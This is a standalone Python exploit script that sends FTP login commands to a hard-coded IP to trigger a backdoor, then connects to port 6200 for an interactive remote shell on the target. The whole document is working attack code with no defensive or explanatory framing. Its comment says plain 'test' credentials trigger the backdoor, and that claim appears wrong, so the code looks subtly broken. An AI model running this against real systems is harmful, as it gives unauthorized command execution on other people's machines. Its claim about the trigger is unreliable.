import socket
import time

# Target information
target_ip = "172.20.185.1"  # Replace with the target IP address
ftp_port = 21  # Default FTP port
shell_port = 6200  # Backdoor shell port

def trigger_backdoor():
    """
    Trigger the FTP backdoor by sending USER and PASS commands with a special payload.
    """
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((target_ip, ftp_port))
    
    # Receive FTP banner
    banner = s.recv(1024)
    print("[+] FTP Banner:", banner.decode().strip())
    
    # Send the backdoor trigger (USER and PASS with 'test' credentials)
    s.send(b'USER test\r\n')
    time.sleep(1)
    s.send(b'PASS test\r\n')
    
    # Close the FTP connection after triggering the backdoor
    s.close()

def connect_shell():
    """
    Connect to the backdoor shell and execute commands interactively.
    """
    try:
        # Create a new socket to connect to the backdoor shell
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((target_ip, shell_port))
        print("[+] Backdoor shell connected!")

        while True:
            # Read user input for commands to run on the remote machine
            cmd = input("Shell> ")
            s.send(cmd.encode() + b"\n")  # Send command to the shell
            
            # Receive and print the command result
            result = s.recv(4096)
            print(result.decode(), end="")
    
    except Exception as e:
        print(f"[-] Failed to connect to backdoor shell. Error: {e}")

if __name__ == "__main__":
    # Trigger the backdoor and then connect to the shell
    trigger_backdoor()
    time.sleep(2)  # Give time for the backdoor to trigger
    connect_shell()
